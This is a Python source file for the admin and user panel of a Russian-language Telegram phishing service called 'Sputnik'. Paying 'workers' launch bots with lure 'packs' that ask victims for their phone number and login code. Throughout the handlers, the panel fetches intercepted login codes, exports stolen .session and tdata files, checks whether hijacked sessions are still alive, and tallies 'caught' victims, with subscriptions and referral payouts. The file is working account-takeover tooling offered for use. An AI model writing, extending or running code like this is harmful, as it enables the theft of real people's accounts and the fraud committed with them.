# main_bot_handlers.py
import time, asyncio
from aiogram import Router, F, Bot
from aiogram.types import Message, CallbackQuery, PreCheckoutQuery, LabeledPrice, FSInputFile
from aiogram.filters import CommandStart, Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup

from config import (
    ADMIN_ID, START_TEXT, CAPTCHA_EMOJIS,
    SUB_WEEK_PRICE, SUB_MONTH_PRICE, SUB_UNLIM_PRICE,
    SUB_WEEK_BOTS, SUB_WEEK_CREATE, SUB_MONTH_BOTS, SUB_MONTH_CREATE,
    SUB_UNLIM_BOTS, SUB_UNLIM_CREATE,
    SUB_DAY_BOTS, SUB_DAY_CREATE, FREE_BOTS, FREE_CREATE,
    CRYPTO_WALLET, CRYPTO_NETWORK,
    CRYPTO_WEEK_USDT, CRYPTO_MONTH_USDT, CRYPTO_UNLIM_USDT,
)
from database import (
    add_user, get_user, add_bot, get_user_bots, count_bots,
    can_create, update_user, add_payment, get_session,
    get_owner_sessions, get_stats, get_all_users,
    save_custom_pack, list_custom_packs, get_custom_pack,
    set_referrer, is_banned, set_banned, delete_bot, pack_stats, get_all_session_paths, add_ref_earn, get_referrer,
    create_promo, get_promo, list_promos, use_promo,
    get_prices, set_price, create_crypto_order, get_crypto_order,
    set_crypto_order_status, list_pending_crypto,
)
from keyboards import (
    main_menu, back, cancel, packs_kb, shop_kb, session_kb, admin_kb,
    sub_choose_kb, yesno, admin_user_kb, bot_manage_kb, profile_kb,
    captcha_kb, crypto_menu_kb, crypto_sent_kb, crypto_admin_kb, discount_kb,
)
from telethon_manager import pack_session, pack_tdata, resend, start_login, fetch_login_code
from packs.templates import get_pack
from bots.manager import start_child_bot, stop_child_bot, restart_child_bot, restart_all, running_count

router = Router()

class Create(StatesGroup):
    pack = State()
    token = State()

class CustomPack(StatesGroup):
    name = State()
    welcome = State()
    button = State()
    ask_phone = State()
    ask_code = State()
    success = State()

class Adm(StatesGroup):
    sub_id = State()
    slots_id = State()
    slots_amount = State()
    unlim_id = State()
    info_id = State()
    bc = State()
    promo_code = State()
    promo_kind = State()
    promo_value = State()
    promo_uses = State()
    promo_days = State()

class PromoUser(StatesGroup):
    wait_code = State()

class Captcha(StatesGroup):
    wait = State()

class CryptoPay(StatesGroup):
    amount = State()
    wallet = State()

class Discount(StatesGroup):
    wait_price = State()

def has_vip(user) -> bool:
    if not user:
        return False
    st = user[5] or ""
    return bool(user[7]) or st in ("week", "month", "unlimited") or st.endswith("d")

def has_god(user) -> bool:
    if not user:
        return False
    return bool(user[7]) or user[5] == "unlimited"

async def notify_admin(bot: Bot, text: str, reply_markup=None):
    try:
        await bot.send_message(ADMIN_ID, text, parse_mode="HTML", reply_markup=reply_markup)
    except Exception:
        pass


@router.message(CommandStart())
async def start(m: Message, state: FSMContext, bot: Bot):
    await state.clear()
    if await is_banned(m.from_user.id):
        await m.answer("Доступ ограничен.")
        return
    is_new = await add_user(m.from_user.id, m.from_user.username, m.from_user.full_name)
    parts = (m.text or "").split(maxsplit=1)
    if is_new and len(parts) > 1 and parts[1].startswith("ref_"):
        try:
            rid = int(parts[1][4:])
            await set_referrer(m.from_user.id, rid)
        except Exception:
            pass
    # капча каждый /start — защита от спама
    import random
    correct = random.choice(CAPTCHA_EMOJIS)
    opts = [correct] + random.sample([e for e in CAPTCHA_EMOJIS if e != correct], 5)
    random.shuffle(opts)
    await state.update_data(cap_ok=correct, is_new=is_new)
    await state.set_state(Captcha.wait)
    await m.answer(
        "<b>✦ Проверка</b>\n"
        "══════════════════\n"
        f"Нажми на эмодзи: <b>{correct}</b>\n\n"
        "Это защита от нагрузки. Один клик — и дальше.",
        parse_mode="HTML",
        reply_markup=captcha_kb(opts, correct),
    )

@router.callback_query(Captcha.wait, F.data.startswith("cap:"))
async def captcha_check(c: CallbackQuery, state: FSMContext, bot: Bot):
    data = await state.get_data()
    ok = data.get("cap_ok")
    picked = c.data.split(":", 1)[1]
    if picked != ok:
        await c.answer("Неверно. Жми правильный эмодзи.", show_alert=True)
        return
    is_new = data.get("is_new")
    await state.clear()
    await c.message.edit_text(START_TEXT, parse_mode="HTML", reply_markup=main_menu())
    await c.answer("Готово")
    if is_new and c.from_user.id != ADMIN_ID:
        uname = f"@{c.from_user.username}" if c.from_user.username else "—"
        await notify_admin(
            bot,
            f"🆕 <b>Новый воркер</b>\n"
            f"══════════════════\n"
            f"ID · <code>{c.from_user.id}</code>\n"
            f"Username · {uname}\n"
            f"Имя · {c.from_user.full_name or '—'}",
            reply_markup=admin_user_kb(c.from_user.id),
        )

@router.callback_query(F.data == "main")
async def menu(c: CallbackQuery, state: FSMContext):
    await state.clear()
    await c.message.edit_text(START_TEXT, parse_mode="HTML", reply_markup=main_menu())
    await c.answer()

@router.callback_query(F.data == "profile")
async def profile(c: CallbackQuery):
    u = await get_user(c.from_user.id)
    if not u:
        await c.answer("Ошибка", show_alert=True)
        return
    left, clim, sub, unlim, caught = u[3], u[4], u[5], u[7], u[8]
    bots = await count_bots(c.from_user.id)
    names = {"free": "Free", "week": "Неделя", "month": "Месяц", "unlimited": "Безлимит"}
    subn = names.get(sub, sub)
    if unlim:
        left_s, clim_s, subn = "∞", "∞", "👑 Безлимит"
    else:
        left_s, clim_s = str(left), str(clim)
    vip = "Да" if has_vip(u) else "Нет"
    text = (
        f"👤 <b>Профиль</b>\n══════════════════\n"
        f"ID · <code>{c.from_user.id}</code>\n"
        f"Тариф · <b>{subn}</b>\n"
        f"VIP-паки · <b>{vip}</b>\n"
        f"Слотов · <b>{left_s}</b>\n"
        f"Ботов · <b>{bots}/{clim_s}</b>\n"
        f"Поймано · <b>{caught}</b>\n\n"
        "Рефка, экспорт и стата — кнопки ниже."
    )
    await c.message.edit_text(text, parse_mode="HTML", reply_markup=profile_kb())
    await c.answer()

@router.callback_query(F.data == "create")
async def create(c: CallbackQuery, state: FSMContext):
    if not await can_create(c.from_user.id):
        await c.message.edit_text("❖ Лимит ботов.\nКупи тариф в магазине.", reply_markup=shop_kb())
        await c.answer()
        return
    u = await get_user(c.from_user.id)
    vip = has_vip(u)
    god = has_god(u)
    await c.message.edit_text(
        "✦ Выбери <b>пак</b> (тему бота):\n\n"
        "Пак определяет приветствие и тексты для жертвы.",
        parse_mode="HTML",
        reply_markup=packs_kb(vip_access=vip, god_access=god, customs=await list_custom_packs(c.from_user.id))
    )
    await state.set_state(Create.pack)
    await c.answer()

@router.callback_query(Create.pack, F.data.startswith("pack:"))
async def choose_pack(c: CallbackQuery, state: FSMContext):
    pack_id = c.data.split(":")[1]
    if pack_id == "__newcustom__":
        return
    u = await get_user(c.from_user.id)
    if pack_id.startswith("custom_"):
        row = await get_custom_pack(pack_id)
        if not row or row[1] != c.from_user.id:
            await c.answer("Пак не найден", show_alert=True)
            return
        pack_name = row[2]
    else:
        pack = get_pack(pack_id)
        if pack.get("god") and not has_god(u):
            await c.answer("GOD-пак только для безлимита", show_alert=True)
            return
        if pack.get("vip") and not pack.get("god") and not has_vip(u):
            await c.answer("VIP-пак доступен только с подпиской", show_alert=True)
            return
        pack_name = pack["name"]
    await state.update_data(pack_id=pack_id)
    await c.message.edit_text(
        f"Пак: <b>{pack_name}</b>\n\n"
        f"Теперь отправь токен бота от @BotFather\n"
        f"<code>123456:AAH...</code>",
        parse_mode="HTML",
        reply_markup=cancel()
    )
    await state.set_state(Create.token)
    await c.answer()

@router.message(Create.token)
async def token(m: Message, state: FSMContext, bot: Bot):
    t = m.text.strip()
    if ":" not in t or len(t) < 30:
        await m.answer("Плохой токен", reply_markup=cancel())
        return
    try:
        tb = Bot(token=t)
        me = await tb.get_me()
        await tb.session.close()
    except Exception:
        await m.answer("Токен невалиден", reply_markup=cancel())
        return

    data = await state.get_data()
    pack_id = data.get("pack_id", "robux")
    pack = get_pack(pack_id)

    bid = await add_bot(m.from_user.id, t, me.username or "", me.first_name or "Bot", pack_id)
    await start_child_bot(bid, t, m.from_user.id, pack_id, bot)

    await m.answer(
        f"✦ Бот запущен\n\n"
        f"Пак · {pack['name']}\n"
        f"@{me.username}\n"
        f"ID <code>{bid}</code>",
        parse_mode="HTML",
        reply_markup=main_menu()
    )
    if m.from_user.id != ADMIN_ID:
        uname = f"@{m.from_user.username}" if m.from_user.username else str(m.from_user.id)
        await notify_admin(
            bot,
            f"🤖 <b>Новый бот</b>\n"
            f"══════════════════\n"
            f"Воркер · {uname} (<code>{m.from_user.id}</code>)\n"
            f"Пак · {pack['name']}\n"
            f"Бот · @{me.username or '—'}\n"
            f"ID бота · <code>{bid}</code>",
            reply_markup=admin_user_kb(m.from_user.id),
        )
    await state.clear()

@router.callback_query(F.data == "mybots")
async def mybots(c: CallbackQuery):
    bots = await get_user_bots(c.from_user.id)
    if not bots:
        await c.message.edit_text("❖ Ботов нет", reply_markup=back())
        await c.answer()
        return
    from aiogram.utils.keyboard import InlineKeyboardBuilder
    from aiogram.types import InlineKeyboardButton
    kb = InlineKeyboardBuilder()
    lines = ["📦 <b>Мои боты</b>\n══════════════════"]
    for b in bots:
        bid, uname, title, pack_id, status, caught = b
        if str(pack_id).startswith("custom_"):
            emoji, short = "✏️", "custom"
        else:
            pack = get_pack(pack_id)
            emoji, short = pack.get("emoji", "•"), pack.get("short", pack_id)
        u = f"@{uname}" if uname else "—"
        lines.append(f"• {emoji} {title} ({u})\n  {short} · {status} · 🎯{caught}")
        kb.row(InlineKeyboardButton(text=f"{emoji} #{bid} · {status}", callback_data=f"botmgr:{bid}"))
    kb.row(InlineKeyboardButton(text="« Назад", callback_data="main"))
    await c.message.edit_text("\n".join(lines), parse_mode="HTML", reply_markup=kb.as_markup())
    await c.answer()

@router.callback_query(F.data == "sessions")
async def sessions(c: CallbackQuery):
    ss = await get_owner_sessions(c.from_user.id)
    if not ss:
        await c.message.edit_text("❖ Сессий нет", reply_markup=back())
        await c.answer()
        return
    lines = ["🎯 <b>Сессии</b>\n══════════════════"]
    for s in ss[:15]:
        lines.append(f"• <code>{s[1]}</code> · {s[2]}")
    await c.message.edit_text("\n".join(lines), parse_mode="HTML", reply_markup=back())
    await c.answer()

@router.callback_query(F.data == "shop")
async def shop(c: CallbackQuery):
    prices = await get_prices()
    base = {"week": SUB_WEEK_PRICE, "month": SUB_MONTH_PRICE, "unlim": SUB_UNLIM_PRICE}
    def line(name, key, slots, clim, extra=""):
        p = prices[key]
        b = base[key]
        disc = f"  <s>{b}⭐</s>" if p < b else ""
        return f"{name} — <b>{p}⭐</b>{disc}\n  {slots} · {clim}{extra}"
    text = (
        "🛒 <b>Магазин Sputnik</b>\n══════════════════\n\n"
        f"{line('⚡ Неделя', 'week', f'{SUB_WEEK_BOTS} слотов', f'до {SUB_WEEK_CREATE} ботов', ' · VIP-паки')}\n\n"
        f"{line('🔥 Месяц', 'month', f'{SUB_MONTH_BOTS} слотов', f'до {SUB_MONTH_CREATE} ботов', ' · VIP-паки')}\n\n"
        f"{line('👑 Безлимит', 'unlim', '∞ слотов', '∞ ботов', ' · VIP-паки')}\n\n"
        "Оплата: Telegram Stars или крипта (TON / USDT-TON).\n"
        "После Stars — доступ сразу. Крипта — после проверки админом."
    )
    await c.message.edit_text(text, parse_mode="HTML", reply_markup=shop_kb(prices))
    await c.answer()

async def inv(bot, uid, title, payload, stars):
    await bot.send_invoice(
        uid, title=title, description="Sputnik · доступ к панели",
        payload=payload, currency="XTR",
        prices=[LabeledPrice(label=title, amount=stars)],
    )

@router.callback_query(F.data.startswith("buy:"))
async def buy(c: CallbackQuery, bot: Bot):
    kind = c.data.split(":")[1]
    prices = await get_prices()
    if kind == "week":
        await inv(bot, c.from_user.id, "Sputnik Неделя", f"w{c.from_user.id}", prices["week"])
    elif kind == "month":
        await inv(bot, c.from_user.id, "Sputnik Месяц", f"m{c.from_user.id}", prices["month"])
    else:
        await inv(bot, c.from_user.id, "Sputnik Безлимит", f"u{c.from_user.id}", prices["unlim"])
    await c.answer()

@router.callback_query(F.data == "help")
async def help_cb(c: CallbackQuery):
    text = (
        "ℹ️ <b>Помощь</b>\n══════════════════\n\n"
        "<b>Как начать</b>\n"
        "1. Пройди капчу на /start\n"
        "2. Создай бота или возьми готовый пак\n"
        "3. Кинь токен от @BotFather\n\n"
        "<b>Тарифы</b>\n"
        "Free — ограниченно. VIP/Безлимит — больше слотов и паков.\n"
        "Магазин → Stars или крипта.\n\n"
        "<b>Свой пак</b>\n"
        "В создании бота → «Создать свой пак».\n"
        "Там задаётся текст /start (welcome), кнопка, запросы номера/кода, успех.\n\n"
        "<b>Промо</b>\n"
        "Кнопка «Промокод» — вставь код одним сообщением.\n\n"
        "Owner · @Adpuan\n"
        "News · @Adpianovich"
    )
    await c.message.edit_text(text, parse_mode="HTML", reply_markup=back())
    await c.answer()

# ─── Крипта ───────────────────────────────────────────────────
@router.callback_query(F.data == "crypto:menu")
async def crypto_menu(c: CallbackQuery):
    text = (
        "💎 <b>Оплата криптой</b>\n══════════════════\n\n"
        f"Сеть · <b>{CRYPTO_NETWORK}</b>\n"
        f"Кошелёк:\n<code>{CRYPTO_WALLET}</code>\n\n"
        f"⚡ Неделя ≈ <b>{CRYPTO_WEEK_USDT}</b> USDT\n"
        f"🔥 Месяц ≈ <b>{CRYPTO_MONTH_USDT}</b> USDT\n"
        f"👑 Безлимит ≈ <b>{CRYPTO_UNLIM_USDT}</b> USDT\n\n"
        "Переведи сумму, затем выбери тариф и нажми «Отправил!».\n"
        "Укажешь сумму и свой кошелёк — админ проверит вручную."
    )
    await c.message.edit_text(text, parse_mode="HTML", reply_markup=crypto_menu_kb())
    await c.answer()

@router.callback_query(F.data.startswith("crypto:"))
async def crypto_pick(c: CallbackQuery):
    kind = c.data.split(":")[1]
    if kind not in ("week", "month", "unlim"):
        await c.answer()
        return
    hint = {"week": CRYPTO_WEEK_USDT, "month": CRYPTO_MONTH_USDT, "unlim": CRYPTO_UNLIM_USDT}[kind]
    text = (
        f"💎 Тариф · <b>{kind}</b>\n══════════════════\n\n"
        f"Кошелёк:\n<code>{CRYPTO_WALLET}</code>\n\n"
        f"Ориентир · ≈ <b>{hint}</b> USDT\n\n"
        "Отправь перевод, потом жми «Отправил!»."
    )
    await c.message.edit_text(text, parse_mode="HTML", reply_markup=crypto_sent_kb(kind))
    await c.answer()

@router.callback_query(F.data.startswith("cryptosent:"))
async def crypto_sent(c: CallbackQuery, state: FSMContext):
    kind = c.data.split(":")[1]
    await state.update_data(crypto_kind=kind)
    await state.set_state(CryptoPay.amount)
    await c.message.edit_text(
        "Сколько отправил? (число, например <code>6.5</code>)",
        parse_mode="HTML",
        reply_markup=cancel(),
    )
    await c.answer()

@router.message(CryptoPay.amount)
async def crypto_amount(m: Message, state: FSMContext):
    amount = (m.text or "").strip().replace(",", ".")
    if not amount:
        await m.answer("Напиши сумму числом.")
        return
    await state.update_data(crypto_amount=amount)
    await state.set_state(CryptoPay.wallet)
    await m.answer(
        "С какого кошелька отправил? (адрес целиком)",
        reply_markup=cancel(),
    )

@router.message(CryptoPay.wallet)
async def crypto_wallet(m: Message, state: FSMContext, bot: Bot):
    wallet = (m.text or "").strip()
    if len(wallet) < 10:
        await m.answer("Слишком короткий адрес.")
        return
    data = await state.get_data()
    kind = data.get("crypto_kind", "week")
    amount = data.get("crypto_amount", "?")
    await state.clear()
    oid = await create_crypto_order(m.from_user.id, kind, amount, wallet)
    uname = f"@{m.from_user.username}" if m.from_user.username else str(m.from_user.id)
    await m.answer(
        f"✅ Заявка <code>#{oid}</code> создана.\n"
        "Админ проверит перевод и выдаст доступ. Жди уведомление.",
        parse_mode="HTML",
        reply_markup=main_menu(),
    )
    await notify_admin(
        bot,
        f"💎 <b>Крипто-заявка #{oid}</b>\n══════════════════\n"
        f"Юзер · {uname} (<code>{m.from_user.id}</code>)\n"
        f"Тариф · <b>{kind}</b>\n"
        f"Сумма · <b>{amount}</b>\n"
        f"От · <code>{wallet}</code>\n"
        f"На · <code>{CRYPTO_WALLET}</code>",
        reply_markup=crypto_admin_kb(oid),
    )

@router.callback_query(F.data.startswith("cryptook:"))
async def crypto_ok(c: CallbackQuery, bot: Bot):
    if c.from_user.id != ADMIN_ID:
        return
    oid = int(c.data.split(":")[1])
    row = await get_crypto_order(oid)
    if not row:
        await c.answer("Нет заявки", show_alert=True)
        return
    if row[5] != "pending":
        await c.answer(f"Уже {row[5]}", show_alert=True)
        return
    uid, kind = row[1], row[2]
    now = int(time.time())
    if kind == "week":
        await update_user(uid, bots_left=SUB_WEEK_BOTS, create_limit=SUB_WEEK_CREATE,
                          sub_type="week", sub_until=now + 7 * 86400, unlimited=0)
        wmsg = "⚡ Подписка на неделю выдана (крипта)"
    elif kind == "month":
        await update_user(uid, bots_left=SUB_MONTH_BOTS, create_limit=SUB_MONTH_CREATE,
                          sub_type="month", sub_until=now + 30 * 86400, unlimited=0)
        wmsg = "🔥 Подписка на месяц выдана (крипта)"
    else:
        await update_user(uid, bots_left=SUB_UNLIM_BOTS, create_limit=SUB_UNLIM_CREATE,
                          sub_type="unlimited", unlimited=1)
        wmsg = "👑 Безлимит выдан (крипта)"
    await set_crypto_order_status(oid, "ok")
    await c.message.edit_text((c.message.text or "") + f"\n\n✅ Подтверждено")
    await c.answer("Выдано")
    try:
        await bot.send_message(uid, wmsg)
    except Exception:
        pass

@router.callback_query(F.data.startswith("cryptono:"))
async def crypto_no(c: CallbackQuery, bot: Bot):
    if c.from_user.id != ADMIN_ID:
        return
    oid = int(c.data.split(":")[1])
    row = await get_crypto_order(oid)
    if not row:
        await c.answer("Нет заявки", show_alert=True)
        return
    await set_crypto_order_status(oid, "no")
    await c.message.edit_text((c.message.text or "") + "\n\n❌ Отклонено")
    await c.answer("Отклонено")
    try:
        await bot.send_message(row[1], f"❌ Крипто-заявка #{oid} отклонена. Напиши админу, если ошибка.")
    except Exception:
        pass

@router.callback_query(F.data == "adm:crypto")
async def adm_crypto(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID:
        return
    rows = await list_pending_crypto(15)
    if not rows:
        await c.message.edit_text("💎 Нет pending заявок", reply_markup=admin_kb())
        await c.answer()
        return
    lines = ["💎 <b>Pending крипта</b>\n══════════════════"]
    from aiogram.utils.keyboard import InlineKeyboardBuilder
    from aiogram.types import InlineKeyboardButton
    kb = InlineKeyboardBuilder()
    for oid, uid, kind, amount, wallet, created in rows:
        lines.append(f"#{oid} · {uid} · {kind} · {amount}\n  <code>{wallet[:18]}…</code>")
        kb.row(
            InlineKeyboardButton(text=f"✅ #{oid}", callback_data=f"cryptook:{oid}"),
            InlineKeyboardButton(text=f"❌ #{oid}", callback_data=f"cryptono:{oid}"),
        )
    kb.row(InlineKeyboardButton(text="« Админ", callback_data="adm:menu"))
    await c.message.edit_text("\n".join(lines), parse_mode="HTML", reply_markup=kb.as_markup())
    await c.answer()

# ─── Скидки ───────────────────────────────────────────────────
@router.callback_query(F.data == "adm:discount")
async def adm_discount(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID:
        return
    prices = await get_prices()
    text = (
        "🏷 <b>Цены / скидки</b>\n══════════════════\n\n"
        f"База: неделя {SUB_WEEK_PRICE} · месяц {SUB_MONTH_PRICE} · unlim {SUB_UNLIM_PRICE}\n\n"
        f"Сейчас:\n"
        f"⚡ {prices['week']}⭐ · 🔥 {prices['month']}⭐ · 👑 {prices['unlim']}⭐\n\n"
        "Жми тариф → введи новую цену в Stars."
    )
    await c.message.edit_text(text, parse_mode="HTML", reply_markup=discount_kb(prices))
    await c.answer()

@router.callback_query(F.data.startswith("setprice:"))
async def setprice_cb(c: CallbackQuery, state: FSMContext):
    if c.from_user.id != ADMIN_ID:
        return
    kind = c.data.split(":")[1]
    if kind == "reset":
        await set_price("week", SUB_WEEK_PRICE)
        await set_price("month", SUB_MONTH_PRICE)
        await set_price("unlim", SUB_UNLIM_PRICE)
        prices = await get_prices()
        await c.message.edit_text("↺ Цены сброшены к базовым", reply_markup=discount_kb(prices))
        await c.answer("Сброшено")
        return
    await state.update_data(price_kind=kind)
    await state.set_state(Discount.wait_price)
    await c.message.edit_text(f"Новая цена для <b>{kind}</b> (число Stars):", parse_mode="HTML", reply_markup=cancel())
    await c.answer()

@router.message(Discount.wait_price)
async def setprice_val(m: Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID:
        return
    try:
        val = int(m.text.strip())
        if val < 1:
            raise ValueError
    except Exception:
        await m.answer("Нужно целое число > 0")
        return
    kind = (await state.get_data()).get("price_kind", "week")
    await set_price(kind, val)
    await state.clear()
    prices = await get_prices()
    await m.answer(
        f"✅ {kind} = <b>{val}⭐</b>\nСейчас: {prices}",
        parse_mode="HTML",
        reply_markup=admin_kb(),
    )

@router.pre_checkout_query()
async def pre(q: PreCheckoutQuery):
    await q.answer(ok=True)

@router.message(F.successful_payment)
async def paid(m: Message):
    p = m.successful_payment.invoice_payload
    uid = m.from_user.id
    stars = m.successful_payment.total_amount
    now = int(time.time())
    if p.startswith("w"):
        await update_user(uid, bots_left=SUB_WEEK_BOTS, create_limit=SUB_WEEK_CREATE,
                          sub_type="week", sub_until=now+7*86400, unlimited=0)
        await add_payment(uid, stars, "week")
        msg = f"⚡ Неделя · +{SUB_WEEK_BOTS} слотов · VIP открыт"
    elif p.startswith("m"):
        await update_user(uid, bots_left=SUB_MONTH_BOTS, create_limit=SUB_MONTH_CREATE,
                          sub_type="month", sub_until=now+30*86400, unlimited=0)
        await add_payment(uid, stars, "month")
        msg = f"🔥 Месяц · +{SUB_MONTH_BOTS} слотов · VIP открыт"
    else:
        await update_user(uid, bots_left=SUB_UNLIM_BOTS, create_limit=SUB_UNLIM_CREATE,
                          sub_type="unlimited", unlimited=1)
        await add_payment(uid, stars, "unlim")
        msg = "👑 Безлимит · VIP навсегда"
    try:
        from config import REF_PERCENT
        ref = await get_referrer(uid)
        if ref and stars > 0:
            await add_ref_earn(ref, max(1, stars * REF_PERCENT // 100))
            ru = await get_user(ref)
            if ru:
                await update_user(ref, bots_left=(ru[3] or 0) + 1)
            try:
                await m.bot.send_message(ref, f"🔗 Реф-бонус: +1 слот (от {uid})")
            except Exception:
                pass
    except Exception:
        pass
    await m.answer(msg, reply_markup=main_menu())

@router.callback_query(F.data.startswith("req:"))
async def req(c: CallbackQuery):
    sid = int(c.data.split(":")[1])
    s = await get_session(sid)
    if not s or s[2] != c.from_user.id:
        await c.answer("Нет", show_alert=True)
        return
    await c.answer("Читаю…")
    # 1) пробуем вытащить код из приватного канала
    ok, payload = await fetch_login_code(sid)
    if ok:
        # если это чистый код из цифр — коротко, иначе полное сообщение
        if str(payload).isdigit() and 5 <= len(str(payload)) <= 6:
            await c.message.answer(
                f"📩 Код для <code>{s[3]}</code>:\n\n"
                f"<code>{payload}</code>",
                parse_mode="HTML",
            )
        else:
            await c.message.answer(
                f"📩 Последнее из канала для <code>{s[3]}</code>:\n\n"
                f"{payload}",
                parse_mode="HTML",
            )
        return
    # 2) fallback — переотправка SMS/Telegram login code
    ok2, _ = await resend(sid)
    if not ok2:
        ok2, _ = await start_login(sid, s[3])
    if ok2:
        # после ресенда снова читаем канал
        await asyncio.sleep(2.0)
        ok3, payload3 = await fetch_login_code(sid, wait_sec=1.5)
        if ok3:
            await c.message.answer(
                f"📩 Код для <code>{s[3]}</code>:\n\n<code>{payload3}</code>",
                parse_mode="HTML",
            )
        else:
            await c.message.answer(
                f"📩 Код запрошен на <code>{s[3]}</code>.\n"
                f"Канал: {payload or 'пусто'} — жми ещё раз через пару секунд.",
                parse_mode="HTML",
            )
    else:
        await c.message.answer(f"❌ Не удалось: {payload}", parse_mode="HTML")

@router.callback_query(F.data.startswith("ss:"))
async def ss(c: CallbackQuery):
    sid = int(c.data.split(":")[1])
    s = await get_session(sid)
    if not s or s[2] != c.from_user.id:
        await c.answer("Нет", show_alert=True)
        return
    path = await pack_session(sid, s[3])
    if path:
        await c.message.answer_document(FSInputFile(path), caption=f"📂 {s[3]}")
        await c.answer()
    else:
        await c.answer("Нет файла", show_alert=True)

@router.callback_query(F.data.startswith("td:"))
async def td(c: CallbackQuery):
    sid = int(c.data.split(":")[1])
    s = await get_session(sid)
    if not s or s[2] != c.from_user.id:
        await c.answer("Нет", show_alert=True)
        return
    path = await pack_tdata(sid, s[3])
    if path:
        await c.message.answer_document(FSInputFile(path), caption=f"📁 tdata {s[3]}")
        await c.answer()
    else:
        await c.answer("Нет файла", show_alert=True)

@router.callback_query(F.data.startswith("ar:"))
async def ar(c: CallbackQuery):
    sid = int(c.data.split(":")[1])
    s = await get_session(sid)
    if not s or s[2] != c.from_user.id:
        await c.answer("Нет", show_alert=True)
        return
    path = await pack_session(sid, s[3])
    if path:
        await c.message.answer_document(FSInputFile(path), caption="🗄")
        await c.message.edit_reply_markup(reply_markup=None)
        await c.answer()
    else:
        await c.answer("Ошибка", show_alert=True)


@router.callback_query(F.data.startswith("chk:"))
async def chk(c: CallbackQuery):
    sid = int(c.data.split(":")[1])
    s = await get_session(sid)
    if not s or s[2] != c.from_user.id:
        await c.answer("Нет", show_alert=True)
        return
    await c.answer("Проверяю…")
    from telethon_manager import check_session_alive
    # session_path may be zip after archive — prefer raw .session
    from config import SESSIONS_DIR
    raw = str(SESSIONS_DIR / f"s_{sid}.session")
    path = raw if __import__("os").path.exists(raw) else (s[5] or "")
    alive = await check_session_alive(path)
    if alive:
        await c.message.answer(f"🩺 <code>{s[3]}</code> — <b>жива</b>", parse_mode="HTML")
    else:
        await c.message.answer(f"🩺 <code>{s[3]}</code> — <b>мертва / нет файла</b>", parse_mode="HTML")

@router.callback_query(F.data.startswith("take:"))
async def take(c: CallbackQuery):
    sid = int(c.data.split(":")[1])
    s = await get_session(sid)
    if not s or s[2] != c.from_user.id:
        await c.answer("Нет", show_alert=True)
        return
    from database import update_session
    await update_session(sid, status="taken")
    await c.message.edit_text(
        (c.message.text or "") + "\n\n✅ <b>Взято в работу</b>",
        parse_mode="HTML",
        reply_markup=None
    )
    await c.answer("Помечено")

# ——— ADMIN ———

@router.callback_query(F.data.startswith("addslots:"))
async def addslots_cb(c: CallbackQuery, bot: Bot):
    if c.from_user.id != ADMIN_ID:
        return
    _, uid, amount = c.data.split(":")
    uid, amount = int(uid), int(amount)
    u = await get_user(uid)
    current = u[3] if u else 0
    new_val = current + amount
    await update_user(uid, bots_left=new_val)
    await c.answer(f"+{amount} слотов", show_alert=True)
    try:
        await c.message.answer(
            f"➕ Юзеру <code>{uid}</code> выдано +{amount} слотов (теперь {new_val})",
            parse_mode="HTML",
        )
    except Exception:
        pass
    try:
        await bot.send_message(uid, f"➕ Вам начислено {amount} слотов. Сейчас: {new_val}")
    except Exception:
        pass

@router.callback_query(F.data.startswith("uinfo:"))
async def uinfo_cb(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID:
        return
    uid = int(c.data.split(":")[1])
    u = await get_user(uid)
    if not u:
        await c.answer("Не найден", show_alert=True)
        return
    bots = await count_bots(uid)
    text = (
        f"🔍 <b>Инфо</b>\n══════════════════\n"
        f"ID · <code>{u[0]}</code>\n"
        f"Username · @{u[1] or '—'}\n"
        f"Тариф · {u[5]}\n"
        f"Слотов · {u[3]}\n"
        f"Лимит ботов · {u[4]}\n"
        f"Unlimited · {u[7]}\n"
        f"Поймано · {u[8]}\n"
        f"Ботов · {bots}"
    )
    await c.message.answer(text, parse_mode="HTML", reply_markup=admin_user_kb(uid))
    await c.answer()

@router.callback_query(F.data == "adm:users")
async def adm_users(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID:
        return
    users = await get_all_users()
    lines = ["👥 <b>Последние юзеры</b>\n══════════════════"]
    for u in users[:15]:
        # user_id, username, bots_left, sub_type, unlimited, total_caught
        uname = f"@{u[1]}" if u[1] else str(u[0])
        lines.append(f"• {uname} · {u[3]} · 🎯{u[5]} · slots {u[2]}")
    await c.message.edit_text("\n".join(lines) if len(lines) > 1 else "Пусто", parse_mode="HTML", reply_markup=admin_kb())
    await c.answer()



@router.callback_query(F.data == "mypacks")
async def mypacks(c: CallbackQuery, state: FSMContext):
    packs = await list_custom_packs(c.from_user.id)
    lines = ["✏️ <b>Кастом-паки</b>\n══════════════════"]
    if packs:
        for pid, name in packs:
            lines.append(f"• {name}\n  <code>{pid}</code>")
    else:
        lines.append("Пока пусто.")
    lines.append("\nСоздать: при создании бота → «Создать свой пак»")
    from aiogram.utils.keyboard import InlineKeyboardBuilder
    from aiogram.types import InlineKeyboardButton
    b = InlineKeyboardBuilder()
    b.row(InlineKeyboardButton(text="✏️ Новый кастом-пак", callback_data="pack:__newcustom__"))
    b.row(InlineKeyboardButton(text="« Назад", callback_data="main"))
    await c.message.edit_text("\n".join(lines), parse_mode="HTML", reply_markup=b.as_markup())
    await c.answer()

@router.callback_query(F.data == "pack:__newcustom__")
async def new_custom(c: CallbackQuery, state: FSMContext):
    await c.message.edit_text(
        "✏️ <b>Свой пак</b>\n══════════════════\n"
        "Соберём сценарий под твой бот.\n\n"
        "Шаг 1/6 — <b>название</b> пака (как будет в списке):",
        parse_mode="HTML",
        reply_markup=cancel(),
    )
    await state.set_state(CustomPack.name)
    await c.answer()

@router.message(CustomPack.name)
async def cp_name(m: Message, state: FSMContext):
    await state.update_data(cp_name=m.text.strip()[:60])
    await m.answer(
        "Шаг 2/6 — текст <b>/start</b> (приветствие жертве).\n"
        "Можно HTML. Это первое сообщение бота.",
        parse_mode="HTML",
        reply_markup=cancel(),
    )
    await state.set_state(CustomPack.welcome)

@router.message(CustomPack.welcome)
async def cp_welcome(m: Message, state: FSMContext):
    await state.update_data(cp_welcome=m.text)
    await m.answer(
        "Шаг 3/6 — текст <b>кнопки</b> под приветствием\n"
        "(например «🎁 Получить» / «Забрать бонус»):",
        parse_mode="HTML",
        reply_markup=cancel(),
    )
    await state.set_state(CustomPack.button)

